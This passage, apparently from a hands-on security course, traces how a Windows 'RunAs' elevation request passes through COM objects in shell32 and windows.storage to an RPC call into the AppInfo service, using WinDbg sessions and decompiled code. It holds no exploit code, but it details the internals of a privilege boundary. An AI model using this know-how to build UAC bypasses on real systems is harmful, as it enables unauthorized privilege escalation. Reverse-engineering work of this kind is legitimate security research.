In COM, the first vtable entry always corresponds to [`IUnknown::QueryInterface`](https://learn.microsoft.com/en-us/windows/win32/api/unknwn/nf-unknwn-iunknown-queryinterface%28refiid_void%29). The function then calls this method with the GUID `{d8820afb-ada1-45db-bd57-cf29047ee2bf}`, presumably to request a particular (undocumented) interface on the association‑array object `assocArray`. If the call succeeds, `v12`, an output parameter, receives a pointer to the requested interface.

```cpp
vTableFirstFunction(assocArray, &GUID_d8820afb_ada1_45db_bd57_cf29047ee2bf, &v12);
```

You can confirm that `vTableFirstFunction` corresponds to `QueryInterface` by inspecting the vtable. To do this, set a breakpoint on the call to `_guard_xfg_dispatch_icall_fptr`, which is a [CFG](https://learn.microsoft.com/en-us/windows/win32/secbp/control-flow-guard#how-does-cfg-really-work)-specific dispatcher located at address `00007ffb4c2f5839`. Because the call is indirect, CFG verifies that the callee is legitimate and present in the allowed call targets by checking the CFG bitmap that stores all valid functions. This prevents calling an arbitrary or unauthorized function/gadget address that could otherwise be reached through exploitation of a vulnerability.

```shell
0:017> uf shell32!CShellExecute::_ExecuteAssoc

<SNIP>
00007ffb`4c2f5828 4c8d45f0        lea     r8,[rbp-10h]
00007ffb`4c2f582c 488d158db25600  lea     rdx,[shell32!GUID_d8820afb_ada1_45db_bd57_cf29047ee2bf (00007ffb`4c860ac0)]  <--- {d8820afb-ada1-45db-bd57-cf29047ee2bf}
00007ffb`4c2f5833 498bce          mov     rcx,r14
00007ffb`4c2f5836 488bc3          mov     rax,rbx
00007ffb`4c2f5839 ff1561035500    call    qword ptr [shell32!_guard_xfg_dispatch_icall_fptr (00007ffb`4c845ba0)]     <---
<SNIP>

0:017> bp 00007ffb`4c2f5839
```

You can resume execution with `g`, and the breakpoint will trigger as soon as the PowerShell command `Start-Process cmd.exe -Verb RunAs` is executed.

```shell
0:017> g

Breakpoint 0 hit
shell32!CShellExecute::_ExecuteAssoc+0x5d:
00007ffb`4c2f5839 ff1561035500    call    qword ptr [shell32!_guard_xfg_dispatch_icall_fptr (00007ffb`4c845ba0)] ds:00007ffb`4c845ba0={ntdll!LdrpDispatchUserCallTarget (00007ffb`4dd1e2d0)
```

`_guard_xfg_dispatch_icall_fptr` always validates the indirect call target and then invokes the function whose address is in `RAX`; inspecting `RAX` shows it points to `windows_storage!CAssocArray::QueryInterface`.

```shell
0:006> u @rax L1
windows_storage!CAssocArray::QueryInterface:
00007ffb`439fac50 4d8bc8          mov     r9,r8
```

At this point, the `vtable` address is stored in `RCX`. You can inspect its contents, which shows `QueryInterface` as the first function in the `vtable`, followed by `AddRef` and `Release`:

```shell
0:006> dqs poi(@rcx)
00007ffb`43f46738  00007ffb`439fac50 windows_storage!CAssocArray::QueryInterface
00007ffb`43f46740  00007ffb`43addc70 windows_storage!CAssocArray::AddRef
00007ffb`43f46748  00007ffb`439faaa0 windows_storage!CAssocArray::Release
00007ffb`43f46750  00007ffb`43a3a8d0 windows_storage!CAssocArray::QueryString
00007ffb`43f46758  00007ffb`439978a0 windows_storage!CAssocArray::QueryDword
00007ffb`43f46760  00007ffb`43a3d310 windows_storage!CAssocArray::QueryGuid
00007ffb`43f46768  00007ffb`43a3d430 windows_storage!CAssocArray::QueryExists
<SNIP>
```

If the call to `QueryInterface` succeeds, `v12` now contains a pointer to the `IAssociationArray` interface. The first field of this interface points to its `vtable` because an object in memory represents its first field (offset 0) as a pointer to its `vtable`. At the moment `QueryInterface` is called, the address of this out variable is located at `rbp-0x10` and is then passed in `r8`. Even if `r8` is modified, you can still inspect the value at `rbp-0x10` to retrieve the interface address once the call returns.

```shell
0:016> dqs poi(@rbp-0x10)
0000022b`5a654470  00007ffb`43f466d0 windows_storage!CAssocArray::`vftable'
0000022b`5a654478  00000000`00000002
0000022b`5a654480  0000022b`5a5e78f0
0000022b`5a654488  00000000`00000000
<SNIP>
```

The function then retrieves the method at offset `0x20` of its vtable, which corresponds to `IAssociationArray::GetList`:

```shell
0:016> dqs poi(poi(@rbp-0x10))+0x20 L1
00007ffb`43f466f0  00007ffb`43ad63a0 windows_storage!CAssocArray::GetList
```

Then, it calls it and its result is stored in `pUnk2`:

```cpp
funcOffset20h = *(void (__fastcall **)(__int64, IUnknown **))(*(_QWORD *)v12 + 0x20i64);
// <...>
funcOffset20h(v5, &pUnk2); // Call to windows_storage!CAssocArray::GetList
```

The function then retrieves the function at the ninth entry of this `vtable` and calls it. This is `QueryObject`, used to create an object capable of executing a specific command. This object is returned in `pUnk1`.

```shell
0:016> dqs poi(@r14)+0x40 L1
00007ffb`43f46778  00007ffb`43aaff20 windows_storage!CAssocArray::QueryObject
```

```cpp
v7 = (*assocArray)[8];  // 9th entry of the vtable (dqs poi(@r14)+0x40 L1)
// <SNIP>
inited = ((__int64 (__fastcall *)(int (__fastcall ***)(struct IAssociationArray *, GUID *, __int64 *), __int64, struct IUnknownVtbl *, GUID *, IUnknown **))v7)(
            assocArray,
            0x2200010i64,
            punkSite[0xD].lpVtbl,
            &GUID_7f9185b0_cb92_43c5_80a9_92277a4f7b54,
            &pUnk1);
```

If `QueryObject` succeeds, `_InitCommandExec` prepares the command to execute. Then, `IUnknown_SetSite` sets the context on `pUnk1`. The method at offset 3 of `pUnk1`'s `vtable` (which is `Execute`) is called to perform the action.

```c
if ( inited >= 0 )
{
  inited = CShellExecute::_InitCommandExec((CShellExecute *)punkSite, pUnk1, (struct IAssociationArray *)assocArray);
  if ( inited >= 0 )
  {
    IUnknown_SetSite(pUnk1, punkSite);
    inited = (*((__int64 (__fastcall **)(IUnknown *))pUnk1->lpVtbl + 9))(pUnk1);  // Call to windows_storage!CBindAndInvokeStaticVerb::Execute
    IUnknown_SetSite(pUnk1, 0i64);
  }
}
```

This can be confirmed by setting a breakpoint on the fourth call to the CFG dispatcher `_guard_xfg_dispatch_icall_fptr`, as done previously.

```shell
0:016> u @rax l1
windows_storage!CBindAndInvokeStaticVerb::Execute:
00007ffb`439b1cf0 488bc4          mov     rax,rsp
```

At this point, the pointer to the `vtable` is in `RCX`, showing that `CBindAndInvokeStaticVerb::Execute` is indeed the ninth entry.

```shell
0:016> dqs poi(@rcx)+9*8 l1
00007ffb`43f42878  00007ffb`439b1cf0 windows_storage!CBindAndInvokeStaticVerb::Execute
```

Now that we have a basic understanding of how COM participates in the function chain, we can see that `CBindAndInvokeStaticVerb::Execute` calls the `TryCreateProcessDdeHandler` method of the same class at line 222 of the compiled output of the function in `windows.Storage.dll`.

```c
__int64 __fastcall CBindAndInvokeStaticVerb::Execute(CBindAndInvokeStaticVerb *this)
{
// <SNIP>

LABEL_16:
  if ( (int)CBindAndInvokeStaticVerb::TryExecuteCommandHandler((char *)this - 16) < 1
    || (int)CBindAndInvokeStaticVerb::TryDropTargetHandler((char *)this - 16) < 1 )
  {
    goto LABEL_23;
  }
  if ( !v4 )
  {
    CBindAndInvokeStaticVerb::TryCreateProcessDdeHandler((char *)this - 16, 0i64);

// <SNIP>
}
```

Starting from this function, the subsequent function call sequence is as follows: `CBindAndInvokeStaticVerb::Execute` -> `CBindAndInvokeStaticVerb::TryCreateProcessDdeHandler` -> `CInvokeCreateProcessVerb::_TryCreateProcess` -> `CInvokeCreateProcessVerb::_PrepareAndCallCreateProcess` -> `CInvokeCreateProcessVerb::CallCreateProcess`. 

Then, the `CInvokeCreateProcessVerb::CallCreateProcess` method triggers the call to `AicLaunchAdminProcess`, and this routine is responsible for displaying the `consent.exe` window.

```c
__int64 __fastcall CInvokeCreateProcessVerb::CallCreateProcess(CInvokeCreateProcessVerb *this)
{
//<SNIP>

LABEL_48:
          v26 = 0;
        }
        packageFamilyNameLength = 0;
        v27 = v22 | 0x100;
        if ( !v26 )
          v27 = v22;
        v28 = AicLaunchAdminProcess(
                v12,
                *((unsigned __int16 **)this + 62),
                v27,
                v46,
                *((WCHAR **)this + 10),
                *((HWND *)this + 22),
                (struct _STARTUPINFOW *)((char *)this + 216),
                (struct _PROCESS_INFORMATION *)((char *)this + 368),
                (enum ELEVATION_REASON *)&packageFamilyNameLength);
      }
      Error = v28;
      if ( v28 > 0 )
        Error = (unsigned __int16)v28 | 0x80070000;
    }

// <SNIP>
}
```

At first, `AicLaunchAdminProcess` (at line 97 in the decompiled output) calls the `AicpCreateBindingHandle` function to create an [RPC](https://learn.microsoft.com/en-us/windows/win32/rpc/rpc-start-page) binding to `ncalrpc:201ef99a-7fa0-444c-9399-19ba84f12a1a` via `AicpCreateBindingHandle` which internally calls RPC-related APIs.

```c
__int64 __fastcall AicLaunchAdminProcess(
        const unsigned __int16 *a1,
        unsigned __int16 *a2,
        int a3,
        int a4,
        WCHAR *a5,
        HWND a6,
        struct _STARTUPINFOW *a7,
        struct _PROCESS_INFORMATION *a8,
        enum ELEVATION_REASON *a9)
{
// <SNIP>

  if ( !qword_180710BF8 || v12 )
  {
    LastError = AicpCreateBindingHandle(L"201ef99a-7fa0-444c-9399-19ba84f12a1a", 0, &Binding);   <------
    if ( LastError )
      goto LABEL_21;
    if ( !v29 )
    {
      if ( _InterlockedCompareExchange64(&qword_180710BF8, (signed __int64)Binding, 0i64) )
        RpcBindingFree(&Binding);
      Binding = 0i64;
    }
  }

// <SNIP>
}
```

At line 181, it then makes an RPC call using [`Ndr64AsyncClientCall`](https://learn.microsoft.com/en-us/windows/win32/api/rpcndr/nf-rpcndr-ndr64asyncclientcall). Note that `ProcNum` is set to 0 here, meaning this call invokes procedure 0 in the AppInfo RPC interface, as we will examine later.


```c
__int64 __fastcall AicLaunchAdminProcess(
        const unsigned __int16 *a1,
        unsigned __int16 *a2,
        int a3,
        int a4,
        unsigned __int16 *a5,
        HWND a6,
        struct _STARTUPINFOW *a7,
        struct _PROCESS_INFORMATION *a8,
        enum ELEVATION_REASON *a9)
{
  // <SNIP>

          BindingHandle = AicpAsyncInitializeHandle(&v56, v16);
          if ( !BindingHandle )
          {
            v17 = v31;
            if ( !v29 )
              v17 = qword_180710BF8;
            LODWORD(v27) = -1;
            LODWORD(v26) = v35;
            LODWORD(v25) = v13;
            Ndr64AsyncClientCall(
              (MIDL_STUBLESS_PROXY_INFO *)&ProxyInfo,        // pProxyInfo
              0,                                             // nProcNum (Procedure Number)
              0i64,                                          // pReturnValue
              &hRpcBinding,
              hBinding,
              ExecutablePath,
              CommandLine,
              StartFlags,
              CreationFlags,
              CurrentDirectory,
              WindowsStation,
              &StartupInfo,
              Hwnd,
              TimeOut,
              ProcessInfo,
              &ElevationType);
            v28 = 1;
          }
          goto LABEL_21;

// <SNIP>
}
```

To examine the RPC interface, we can apply the `MIDL_STUBLESS_PROXY_INFO` structure to ProxyInfo when the function is called. Its first member points to `StubDesc`:

```c
typedef struct _MIDL_STUBLESS_PROXY_INFO
{
    const MIDL_STUB_DESC              *pStubDesc;
    const MIDL_PROC_FORMAT_STRING     *ProcFormatString;
    const unsigned short              *FormatStringOffset;
    const MIDL_TRANSFER_SYNTAX        *pTransferSyntax;
    ULONG                               nCount;
    const NDR_RUNDOWN                 *pRundownRoutines;
    PMIDL_SYNTAX_INFO                   pSyntaxInfo;
} MIDL_STUBLESS_PROXY_INFO;
```
`StubDesc`, which is of type [`MIDL_STUB_DESC`](https://learn.microsoft.com/en-us/windows/win32/api/rpcndr/ns-rpcndr-midl_stub_desc), contains a pointer to `RpcInterfaceInformation`, which leads to the interface details:

```c
typedef struct _MIDL_STUB_DESC {
  void                                 *RpcInterfaceInformation;
  void * )(size_t)                                 *(pfnAllocate;
  void()(void *)                                * pfnFree;
  union {
    handle_t              *pAutoHandle;
    handle_t              *pPrimitiveHandle;
    PGENERIC_BINDING_INFO pGenericBindingInfo;
  } IMPLICIT_HANDLE_INFO;
  const NDR_RUNDOWN                    *apfnNdrRundownRoutines;
  const GENERIC_BINDING_ROUTINE_PAIR   *aGenericBindingRoutinePairs;
  const EXPR_EVAL                      *apfnExprEval;
  const XMIT_ROUTINE_QUINTUPLE         *aXmitQuintuple;
  const unsigned char                  *pFormatTypes;
  int                                  fCheckBounds;
  unsigned long                        Version;
  MALLOC_FREE_STRUCT                   *pMallocFreeStruct;
  long                                 MIDLVersion;
  const COMM_FAULT_OFFSETS             *CommFaultOffsets;
  const USER_MARSHAL_ROUTINE_QUADRUPLE *aUserMarshalQuadruple;
  const NDR_NOTIFY_ROUTINE             *NotifyRoutineTable;
  ULONG_PTR                            mFlags;
  const NDR_CS_ROUTINES                *CsRoutineTables;
  void                                 *ProxyServerInfo;
  const NDR_EXPR_DESC                  *pExprInfo;
} MIDL_STUB_DESC;
```

In WinDbg, while debugging a running `powershell.exe` process, you can set a breakpoint on the `Ndr64AsyncClientCall` function in `RPCRT4.dll`. As before, executing the command `Start-Process cmd.exe -Verb RunAs` will trigger the breakpoint:

```shell
0:017> bp RPCRT4!Ndr64AsyncClientCall

0:017> g
Breakpoint 2 hit
RPCRT4!Ndr64AsyncClientCall:
00007ffb`791e85c0 4c8bdc          mov     r11,rsp
```

You can inspect `ProxyInfo` contained in `RCX` by interpreting it as a structure of type `_MIDL_STUBLESS_PROXY_INFO`.

```shell
0:017> dt combase!_MIDL_STUBLESS_PROXY_INFO @rcx

combase!_MIDL_STUBLESS_PROXY_INFO
   +0x000 pStubDesc        : 0x00007ffb`6e4696e0 _MIDL_STUB_DESC
   +0x008 ProcFormatString : 0x00007ffb`6e4e2eb2  ""
   +0x010 FormatStringOffset : 0x00007ffb`6e4e2e90  -> 0
   +0x018 pTransferSyntax  : 0x00007ffb`6e4e2e78 _RPC_SYNTAX_IDENTIFIER
   +0x020 nCount           : 2
   +0x028 pSyntaxInfo      : 0x00007ffb`6e46f9f0 _MIDL_SYNTAX_INFO
```

`MIDL_STUBLESS_PROXY_INFO` holds a sub-structure of type `MIDL_STUB_DESC`. According to Win32 API Docs: _"The `MIDL_STUB_DESC` structure is a MIDL-generated structure that contains information about the interface stub regarding RPC calls between the client and server."_

```shell
0:017> dx -r1 (*((combase!_MIDL_STUBLESS_PROXY_INFO *)0x7ffb6e435338)).pStubDesc
(*((combase!_MIDL_STUBLESS_PROXY_INFO *)0x7ffb6e435338)).pStubDesc                 : 0x7ffb6e4696e0 [Type: _MIDL_STUB_DESC *]

    [+0x000] RpcInterfaceInformation : 0x7ffb6e46ffb0 [Type: void *]
    [+0x008] pfnAllocate      : 0x7ffb6e3b1690 : windows_storage!MIDL_user_allocate+0x0 [Type: void * (__cdecl*)(unsigned __int64)]
    [+0x010] pfnFree          : 0x7ffb6e3b16b0 : windows_storage!MIDL_user_free+0x0 [Type: void (__cdecl*)(void *)]
    [+0x018] IMPLICIT_HANDLE_INFO [Type: _MIDL_STUB_DESC::<unnamed-type-IMPLICIT_HANDLE_INFO>]
    [+0x020] apfnNdrRundownRoutines : 0x0 [Type: void (__cdecl**)(void *)]

    <SNIP>
```

In `MIDL_STUB_DESC`, `RpcInterfaceInformation` is a structure of type `RPC_CLIENT_INTERFACE`. Applying the [RPC_CLIENT_INTERFACE](https://learn.microsoft.com/en-us/windows/win32/api/rpcdcep/ns-rpcdcep-rpc_client_interface) structure, the second member reveals `InterfaceId` as `201ef99a-7fa0-444c-9399-19ba84f12a1a`, the same used in `AicpCreateBindingHandle`:

```shell
0:017> dt _RPC_CLIENT_INTERFACE 0x7ffb6e46ffb0
combase!_RPC_CLIENT_INTERFACE
   +0x000 Length           : 0x60
   +0x004 InterfaceId      : _RPC_SYNTAX_IDENTIFIER
   +0x018 TransferSyntax   : _RPC_SYNTAX_IDENTIFIER
   +0x030 DispatchTable    : (null)
   +0x038 RpcProtseqEndpointCount : 0
   +0x040 RpcProtseqEndpoint : (null)
   +0x048 Reserved         : 0
   +0x050 InterpreterInfo  : 0x00007ffb`6e435338 Void
   +0x058 Flags            : 0x2000000

0:017> dx -r1 (*((combase!_RPC_SYNTAX_IDENTIFIER *)0x7ffb6e46ffb4))
(*((combase!_RPC_SYNTAX_IDENTIFIER *)0x7ffb6e46ffb4))                 [Type: _RPC_SYNTAX_IDENTIFIER]
    [+0x000] SyntaxGUID       : {201EF99A-7FA0-444C-9399-19BA84F12A1A} [Type: _GUID]
    [+0x010] SyntaxVersion    [Type: _RPC_VERSION]
```

To identify the RPC server, use `Get-RpcServer` from the `NtObjectManager` PowerShell module in an elevated session. Interface `201ef99a-7fa0-444c-9399-19ba84f12a1a` is provided by `appinfo.dll`, which implements the Application Information Service:

```powershell
PS C:\> ls C:\Windows\System32\* | Get-RpcServer | Select-RpcServer -InterfaceId "201ef99a-7fa0-444c-9399-19ba84f12a1a"
                                                                                                                                                                                                                              Name        UUID                                 Ver Procs EPs Service Running
----        ----                                 --- ----- --- ------- -------
appinfo.dll 201ef99a-7fa0-444c-9399-19ba84f12a1a 1.0 7     0   Appinfo False
```

The next sections will focus on the internals of the Application Information (`AppInfo`) service and how it takes over after the RPC call originating from `windows.storage.dll`.


# AppInfo Service Internals - Part 1
---

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>


<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **appinfo.dll.i64**: `C:\Users\Administrator\Desktop\Executables Reverse\appinfo.dll.i64`
- **consent.exe.i64 (Copy)**: `C:\Users\Administrator\Desktop\Executables Reverse\consent.exe.i64`

---

Let us now take a closer look at what happens inside the Application Information Service, which is implemented in `appinfo.dll` and which we will open and analyze with IDA. The AppInfo service uses the `AiEnableDesktopRpcInterface` function to register multiple RPC interfaces through [RpcServerRegisterIfEx](https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-rpcserverregisterifex).


```c
__int64 AiEnableDesktopRpcInterface(void)
{
  char v0; // di
  unsigned int v1; // ebx
  RPC_BINDING_VECTOR *BindingVector; // [rsp+40h] [rbp+8h] BYREF

  v0 = 0;
  BindingVector = 0i64;
  v1 = RpcServerInqBindings(&BindingVector);
  if ( v1 )
    goto LABEL_13;
  v1 = RpcServerRegisterIfEx(&unk_1800251A0, 0i64, 0i64, 0x29u, 0x4D2u, 0i64);
  if ( v1 )
    goto LABEL_13;
  v0 = 1;
  v1 = RpcServerRegisterIfEx(&unk_180025140, 0i64, 0i64, 0x69u, 0x4D2u, AiCOMSecurityCallBack);
  if ( v1 )
    goto LABEL_13;
  v0 = 5;
  v1 = RpcServerRegisterIfEx(&unk_1800250E0, 0i64, 0i64, 0x69u, 0x4D2u, AiMSISecurityCallBack);
  if ( v1 )
    goto LABEL_13;
  v0 = 21;
  v1 = RpcServerRegisterIfEx(&unk_180025080, 0i64, 0i64, 0x69u, 0x4D2u, AiAxISSecurityCallBack);
  if ( v1 )
    goto LABEL_13;
  v0 = 85;
  v1 = RpcEpRegisterW(&unk_1800251A0, BindingVector, 0i64, (RPC_WSTR)L"AppInfo");
  if ( v1
    || (v0 = 87, (v1 = RpcEpRegisterW(&unk_180025140, BindingVector, 0i64, (RPC_WSTR)L"AppInfo")) != 0)
    || (v0 = 95, (v1 = RpcEpRegisterW(&unk_1800250E0, BindingVector, 0i64, (RPC_WSTR)L"AppInfo")) != 0)
    || (v0 = 127, (v1 = RpcEpRegisterW(&unk_180025080, BindingVector, 0i64, (RPC_WSTR)L"AppInfo")) != 0) )
  {
LABEL_13:
    if ( (v0 & 1) != 0 )
      RpcServerUnregisterIf(&unk_1800251A0, 0i64, 1u);

	  // <SNIP>
  return v1;
}
```

Examining the first `RpcServerRegisterIfEx` call, the `IfSpec` MIDL structure (`SERVER_INTERFACE`) reveals an `RPC_SERVER_INTERFACE` containing the InterfaceId `201ef99a-7fa0-444c-9399-19ba84f12a1a`, which matches the GUID used by `AicLaunchAdminProcess`.

```text
.rdata:00000001800251A0 SERVER_INTERFACE dd 60h                  ; Length
.rdata:00000001800251A0                                         ; DATA XREF: AiEnableDesktopRpcInterface(void)+42↑o
.rdata:00000001800251A0                                         ; AiEnableDesktopRpcInterface(void)+125↑o ...
.rdata:00000001800251A4                 dd 201EF99Ah            ; InterfaceId.SyntaxGUID.Data1
.rdata:00000001800251A8                 dw 7FA0h                ; InterfaceId.SyntaxGUID.Data2
.rdata:00000001800251AA                 dw 444Ch                ; InterfaceId.SyntaxGUID.Data3
.rdata:00000001800251AC                 db 93h, 99h, 19h, 0BAh, 84h, 0F1h, 2Ah, 1Ah; InterfaceId.SyntaxGUID.Data4
.rdata:00000001800251B4                 dw 1                    ; InterfaceId.SyntaxVersion.MajorVersion
.rdata:00000001800251B6                 dw 0                    ; InterfaceId.SyntaxVersion.MinorVersion
.rdata:00000001800251B8                 dd 8A885D04h            ; TransferSyntax.SyntaxGUID.Data1
.rdata:00000001800251BC                 dw 1CEBh                ; TransferSyntax.SyntaxGUID.Data2
.rdata:00000001800251BE                 dw 11C9h                ; TransferSyntax.SyntaxGUID.Data3
.rdata:00000001800251C0                 db 9Fh, 0E8h, 8, 0, 2Bh, 10h, 48h, 60h; TransferSyntax.SyntaxGUID.Data4
.rdata:00000001800251C8                 dw 2                    ; TransferSyntax.SyntaxVersion.MajorVersion
.rdata:00000001800251CA                 dw 0                    ; TransferSyntax.SyntaxVersion.MinorVersion
.rdata:00000001800251CC                 db 4 dup(0)
.rdata:00000001800251D0                 dq offset unk_180025570 ; DispatchTable
.rdata:00000001800251D8                 dd 0                    ; RpcProtseqEndpointCount
.rdata:00000001800251DC                 db 4 dup(0)
.rdata:00000001800251E0                 dq 0                    ; RpcProtseqEndpoint
.rdata:00000001800251E8                 dq 0                    ; DefaultManagerEpv
.rdata:00000001800251F0                 dq offset off_180025530 ; InterpreterInfo
.rdata:00000001800251F8                 dd 6000000h             ; Flags
.rdata:00000001800251FC                 db 4 dup(0)
```

This `RPC_SERVER_INTERFACE` structure contains a pointer to the RPC dispatch table in its `InterpreterInfo` field.

```c
typedef struct _RPC_SERVER_INTERFACE
{
    unsigned int Length;
    RPC_SYNTAX_IDENTIFIER InterfaceId;
    RPC_SYNTAX_IDENTIFIER TransferSyntax;
    PRPC_DISPATCH_TABLE DispatchTable;
    unsigned int RpcProtseqEndpointCount;
    PRPC_PROTSEQ_ENDPOINT RpcProtseqEndpoint;
    RPC_MGR_EPV* DefaultManagerEpv;
    void const* InterpreterInfo;   <----
    unsigned int Flags;
} RPC_SERVER_INTERFACE, *PRPC_SERVER_INTERFACE;
```

The actual dispatch table is the second member of the [RPC_DISPATCH_TABLE](https://learn.microsoft.com/en-us/windows/win32/api/rpcdcep/ns-rpcdcep-rpc_dispatch_table) structure.

```text
<SNIP>
.rdata:0000000180025530 ; RPC_SERVER_INTERFACE **DISPATCH_TABLE[2]
.rdata:0000000180025530 DISPATCH_TABLE  dq offset off_180025830 ; DATA XREF: .rdata:SERVER_INTERFACE↑o
.rdata:0000000180025530                                         ; .rdata:00000001800258B8↓o
.rdata:0000000180025538                 dq offset off_1800257F0 	<---- Dispatch Table
.rdata:0000000180025540                 dq offset unk_1800291E2
.rdata:0000000180025548                 dq offset unk_1800291C8 
<SNIP>
```

Based on the `ProcNum` used by `AicLaunchAdminProcess`, the server will invoke `RAiLaunchAdminProcess`, which is located at index `0` of the dispatch table. It is through this dispatch table that the server determines which function to execute.

```text
<SNIP>
.rdata:00000001800257F0 off_1800257F0   dq offset RAiLaunchAdminProcess				; 0
.rdata:00000001800257F0                                         ; DATA XREF: .rdata:0000000180025538↑o
.rdata:00000001800257F8                 dq offset RAiProcessRunOnce					; 1
.rdata:0000000180025800                 dq offset RAiLogonWithSmartCardCreds		; 2
.rdata:0000000180025808                 dq offset RAiOverrideDesktopPromptPolicy	; 3
.rdata:0000000180025810                 dq offset RAiDisableElevationForSession		; 4
.rdata:0000000180025818                 dq offset RAiEnableElevationForSession		; 5
.rdata:0000000180025820                 dq offset RAiForceElevationPromptForCOM		; 6
.rdata:0000000180025828                 align 10h
<SNIP>
```


When an RPC call originates from `Ndr64AsyncClientCall` in `windows.storage.dll` with an `nProcNum` value equal to 0, the `RAiLaunchAdminProcess` function will be invoked to handle the request on the server side within `appinfo.dll`, and will verify the legitimacy of the request before proceeding to launch the elevated process. 

`RAiLaunchAdminProcess` is a rather long function with many details, but we will focus only on the execution flow relevant to the launch of a privileged process. The function first calls `CheckElevationEnabled`, which checks the UAC bit flag via [RtlQueryElevationFlags](https://undoc.airesoft.co.uk/ntdll.dll/RtlQueryElevationFlags.php) at line 476 of its decompilation output:

```c
void __fastcall RAiLaunchAdminProcess(
        struct _RPC_ASYNC_STATE *a1,
        __int64 a2,
        unsigned __int16 *a3,
        unsigned __int16 *a4,
        int a5,
        unsigned int a6,
        unsigned __int16 *a7,
        unsigned __int16 *a8,
        struct _APPINFO_STARTUPINFO *a9,
        __int64 a10,
        int a11,
        struct _PROCESS_INFORMATION *a12,
        unsigned int *a13)
{

// <SNIP>

  if ( v17 > 0x7FFF || v18 > 0x7FFF )
  {
    Reply = 87;
    goto LABEL_339;
  }
  Reply = CheckElevationEnabled(&v160);
  if ( Reply )
  {

// <SNIP>
```

At line 491, [I_RpcBindingInqLocalClientPID](https://learn.microsoft.com/en-us/windows/win32/api/rpcdcep/nf-rpcdcep-i_rpcbindinginqlocalclientpid) retrieves the client PID from the binding handle, allowing the server to identify which process initiated the RPC call. The retrieved PID is stored in a `CLIENT_ID` structure as `UniqueProcess`. [NtOpenProcess](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-ntopenprocess) is then called with this `CLIENT_ID` and a set of initialized `OBJECT_ATTRIBUTES` to obtain a handle to the client process with the desired access rights (`0x1004C0`).

```c
// <SNIP>

  v34 = I_RpcBindingInqLocalClientPID(v13, &Pid);
  if ( v34 )
    goto LABEL_193;
  ClientId.UniqueProcess = (HANDLE)Pid;
  ObjectAttributes.Length = 48;
  memset(&ObjectAttributes.RootDirectory, 0, 20);
  *(_OWORD *)&ObjectAttributes.SecurityDescriptor = 0i64;
  v35 = NtOpenProcess(&ProcessHandle, 0x1004C0u, &ObjectAttributes, &ClientId);
  if ( v35 < 0 )
  {
    v93 = v35;
LABEL_191:
    v94 = RtlNtStatusToDosErrorNoTeb(v93); 

// <SNIP>
```

At line 508, [RpcImpersonateClient](https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-rpcimpersonateclient) impersonates the client, then it duplicates the client token using [NtOpenThreadToken](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntopenthreadtoken) and [NtDuplicateToken](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntduplicatetoken), before calling [RpcRevertToSelf](https://learn.microsoft.com/en-us/windows/win32/api/rpcdce/nf-rpcdce-rpcreverttoself) to end impersonation. This means that after the call, the thread's impersonation token will reflect the client's identity. This allows the server, while still acting on behalf of the client, to hold a separate token handle in `NewTokenHandle` that can be used later.

```c
  v34 = RpcImpersonateClient(0i64);
  if ( v34 )
    goto LABEL_193;
  v36 = NtOpenThreadToken((HANDLE)0xFFFFFFFFFFFFFFFEi64, 0xF01FFu, 1u, &TokenHandle);
  if ( v36 >= 0 )
  {
    ObjectAttributes.Length = 48;
    memset(&ObjectAttributes.RootDirectory, 0, 20);
    *(_OWORD *)&ObjectAttributes.SecurityDescriptor = 0i64;
    v36 = NtDuplicateToken(TokenHandle, 0, &ObjectAttributes, 0, TokenPrimary, &NewTokenHandle);
  }
  v37 = RpcRevertToSelf();
  v34 = v37;
```

At line 528, [NtQueryInformationToken](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntqueryinformationtoken) retrieves the `TokenSessionId` in order to obtain the session identifier (Terminal Services / Remote Desktop / console session) associated with the client’s token as stated by the [Microsoft documentation](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-ntqueryinformationtoken#parameters) on `NtQueryInformationToken`. 

| TokenInformationClass value | Effect on TokenInformation buffer                                                                                                                                                                                                                                                                                                                                         |
| --------------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| TokenSessionId              | The buffer receives a 32-bit value specifying the Terminal Services session identifier associated with the token. If the token is associated with the Terminal Server console session, the session identifier is zero. A nonzero session identifier indicates a Terminal Services client session. In a non-Terminal Services environment, the session identifier is zero. |

```c
// <SNIP>

 if ( !v37 )
  {
    v38 = NtQueryInformationToken(NewTokenHandle, TokenSessionId, &TokenInformation, 4u, &ReturnLength);
    if ( v38 >= 0 )
    {
      v39 = ProcessHandle;
      ProcessHandle = 0i64;
      v40 = NewTokenHandle;

// <SNIP>
```

Then, at line 627, `RAiLaunchAdminProcess` checks whether `ExecutablePath` or `CommandLine` should be used and calls `CreateFileW` to open the executable:

```c
// <SNIP>

  ExecutablePath_2 = v15;
  if ( ExecutablePath_1 )
    ExecutablePath_2 = ExecutablePath_1;
  hFileExecutablePath = CreateFileW(ExecutablePath_2, 0xA0000000, 5u, 0i64, 3u, 0x80u, 0i64);
  if ( hFileExecutablePath == (HANDLE)-1i64 )
  {
    LastError = GetLastError();
    Reply = LastError;
    if ( (LastError == 1920 || LastError == 5) && (unsigned __int8)IsLoadAppExecutionAliasInfoExPresent() )
    {

// <SNIP>
```

Next, at line 862, it calls `CheckElevation` to determine whether the target executable requires elevation in order to determine whether the program must be run with elevated privileges (administrator), according to the rules of User Account Control (UAC). 

```c
// <SNIP>

  if ( ExecutablePath_1 )
    ExecutablePath_3 = ExecutablePath_1;
  else
    ExecutablePath_3 = v15;
  Reply = CheckElevation(ExecutablePath_3, &var_flags, 0i64, &RunLevel, &Reason);
  if ( Reply )
  {
    RpcRevertToSelf();
    goto LABEL_287;
  }

// <SNIP>
```

